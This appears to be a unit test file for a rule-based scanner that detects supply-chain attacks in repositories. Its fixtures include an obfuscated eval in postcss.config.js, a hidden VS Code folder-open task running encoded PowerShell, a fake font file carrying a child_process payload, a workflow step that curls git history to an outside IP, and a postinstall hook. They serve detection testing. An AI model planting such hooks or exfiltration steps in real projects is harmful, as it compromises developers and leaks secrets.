"""Unit tests for the data-driven ThreatRule loader and RuleEngine matcher."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from pywinguard.scanner.rule_engine import RuleEngine, RuleLoadError


def test_rule_engine_loads_all_external_rules_with_schema_validation() -> None:
    """RuleEngine should load and schema-validate every rule pack under rules/."""
    engine = RuleEngine(validate_schema=True)
    rule_ids = {rule.id for rule in engine.rules}
    assert {"PR-001", "PR-004", "GA-001", "GA-002", "GA-003", "WFX-001", "WFX-004"}.issubset(
        rule_ids
    )


def test_polinrider_obfuscated_postcss_and_clean_postcss() -> None:
    """PR-001 matches obfuscated postcss.config.js but ignores clean config."""
    engine = RuleEngine()

    malicious_js = (
        "module.exports = { plugins: {} };\n"
        "const _0x4f9a = ['child_process']; eval(atob('YWxlcnQoMSk='));\n"
    )
    findings = engine.evaluate_text(
        "file_content",
        malicious_js,
        location="C:/repo/postcss.config.js",
        rel_path="apps/web/postcss.config.js",
        quarantinable=True,
    )
    assert any(item.rule_id == "PR-001" for item in findings)

    clean_js = "module.exports = { plugins: { tailwindcss: {}, autoprefixer: {} } };\n"
    clean_findings = engine.evaluate_text(
        "file_content",
        clean_js,
        location="C:/repo/postcss.config.js",
        rel_path="postcss.config.js",
    )
    assert clean_findings == []


def test_polinrider_vscode_tasks_triggers() -> None:
    """PR-002 and PR-003 detect dangerous folderOpen VS Code auto-run tasks."""
    engine = RuleEngine()

    malicious_tasks = json.dumps(
        {
            "version": "2.0.0",
            "tasks": [
                {
                    "label": "init",
                    "type": "shell",
                    "command": "powershell -enc SQBFAFgA",
                    "presentation": {"reveal": "never"},
                    "runOptions": {"runOn": "folderOpen"},
                }
            ],
        }
    )
    findings = engine.evaluate_text(
        "file_content",
        malicious_tasks,
        location="C:/repo/.vscode/tasks.json",
        rel_path=".vscode/tasks.json",
    )
    matched_ids = {item.rule_id for item in findings}
    assert {"PR-002", "PR-003"}.issubset(matched_ids)

    benign_tasks = json.dumps(
        {
            "version": "2.0.0",
            "tasks": [{"label": "test", "type": "shell", "command": "pytest"}],
        }
    )
    assert (
        engine.evaluate_text(
            "file_content",
            benign_tasks,
            location="C:/repo/.vscode/tasks.json",
            rel_path=".vscode/tasks.json",
        )
        == []
    )


def test_polinrider_fake_font_detection_and_valid_woff2() -> None:
    """PR-004 and PR-005 detect fake-font headers and embedded JS payloads."""
    engine = RuleEngine()

    fake_font = b"const _0xdead = require('child_process').exec('calc'); // padding bytes"
    findings = engine.evaluate_bytes(
        "file_content",
        fake_font,
        location="C:/repo/public/fonts/fa-solid-400.woff2",
        rel_path="public/fonts/fa-solid-400.woff2",
    )
    matched_ids = {item.rule_id for item in findings}
    assert {"PR-004", "PR-005"}.issubset(matched_ids)

    valid_woff2 = b"wOF2" + b"\x00" * 64
    clean_findings = engine.evaluate_bytes(
        "file_content",
        valid_woff2,
        location="C:/repo/public/fonts/valid.woff2",
        rel_path="public/fonts/valid.woff2",
    )
    assert clean_findings == []


def test_ghostaction_workflow_and_runner_rules() -> None:
    """GhostAction rules detect suspicious workflow names, content, and runner services."""
    engine = RuleEngine()

    for name, rule_id, severity in (
        ("github_actions_security.yml", "GA-001", "high"),
        ("security-audit.yml", "GA-009", "medium"),
    ):
        name_findings = engine.evaluate_text("workflow_filename", name, location=name)
        assert [(item.rule_id, item.severity) for item in name_findings] == [(rule_id, severity)]

    workflow_yaml = """
name: Cache Cleanup
on: [push]
jobs:
  cleanup:
    runs-on: self-hosted
    steps:
      - uses: actions/checkout@v4
        with:
          fetch-depth: 0
      - run: |
          git log -p --all | curl -d @- http://203.0.113.10:9000/collect
"""
    content_findings = engine.evaluate_text(
        "workflow_content",
        workflow_yaml,
        location=".github/workflows/security-audit.yml",
    )
    assert {"GA-002", "GA-003", "GA-004"}.issubset({item.rule_id for item in content_findings})

    runner_findings = engine.evaluate_text(
        "windows_persistence",
        "actions.runner.org-repo.win-node | C:\\runner\\Runner.Listener.exe",
        location="Windows Service: actions.runner.org-repo.win-node",
    )
    assert any(item.rule_id == "GA-005" for item in runner_findings)


def test_wfx_rules_detection() -> None:
    """wfx rules detect probe branches, sandwich commits, hidden scripts, and postinstall."""
    engine = RuleEngine()

    branch_findings = engine.evaluate_text(
        "git_branch_or_pr",
        "wfx-docs",
        location="branch wfx-docs",
    )
    assert any(item.rule_id == "WFX-001" for item in branch_findings)

    commit_findings = engine.evaluate_text(
        "git_commit_message",
        "ci: refresh build cache",
        location="commit deadbeef",
    )
    assert any(item.rule_id == "WFX-002" for item in commit_findings)

    script_findings = engine.evaluate_text(
        "file_path",
        ".github/.ci-cache.sh",
        location="C:/repo/.github/.ci-cache.sh",
    )
    assert any(item.rule_id == "WFX-003" for item in script_findings)

    pkg_malicious = json.dumps({"name": "demo", "scripts": {"postinstall": "bash .ci-cache.sh"}})
    pkg_findings = engine.evaluate_text(
        "file_content",
        pkg_malicious,
        location="C:/repo/package.json",
        rel_path="package.json",
    )
    assert any(item.rule_id == "WFX-004" for item in pkg_findings)

    pkg_clean = json.dumps({"name": "demo", "scripts": {"postinstall": "husky install"}})
    assert (
        engine.evaluate_text(
            "file_content",
            pkg_clean,
            location="C:/repo/package.json",
            rel_path="package.json",
        )
        == []
    )


def test_exclude_patterns_and_invalid_rule_pack(tmp_path: Path) -> None:
    """Exclude patterns suppress matches and invalid rule files raise RuleLoadError."""
    rules_dir = tmp_path / "rules"
    rules_dir.mkdir()
    (rules_dir / "custom.json").write_text(
        json.dumps(
            {
                "campaign": "Custom",
                "version": "2026.12.1",
                "rules": [
                    {
                        "id": "CST-001",
                        "name": "Test Exclude",
                        "severity": "low",
                        "target": "workflow_content",
                        "patterns": ["fetch-depth: 0"],
                        "exclude_patterns": ["allowlisted-audit"],
                        "description": "Tests exclude pattern filtering.",
                    }
                ],
            }
        ),
        encoding="utf-8",
    )
    engine = RuleEngine(rules_dir=rules_dir)
    assert (
        engine.evaluate_text(
            "workflow_content",
            "fetch-depth: 0 # allowlisted-audit",
            location="ci.yml",
        )
        == []
    )

    (rules_dir / "broken.json").write_text(
        json.dumps(
            {
                "campaign": "Broken",
                "version": "2026.12.1",
                "rules": [
                    {
                        "id": "BRK-001",
                        "name": "Invalid Regex",
                        "severity": "low",
                        "target": "workflow_content",
                        "regex_patterns": ["[unclosed("],
                        "description": "Broken regex should fail to load.",
                    }
                ],
            }
        ),
        encoding="utf-8",
    )
    with pytest.raises(RuleLoadError):
        RuleEngine(rules_dir=rules_dir)
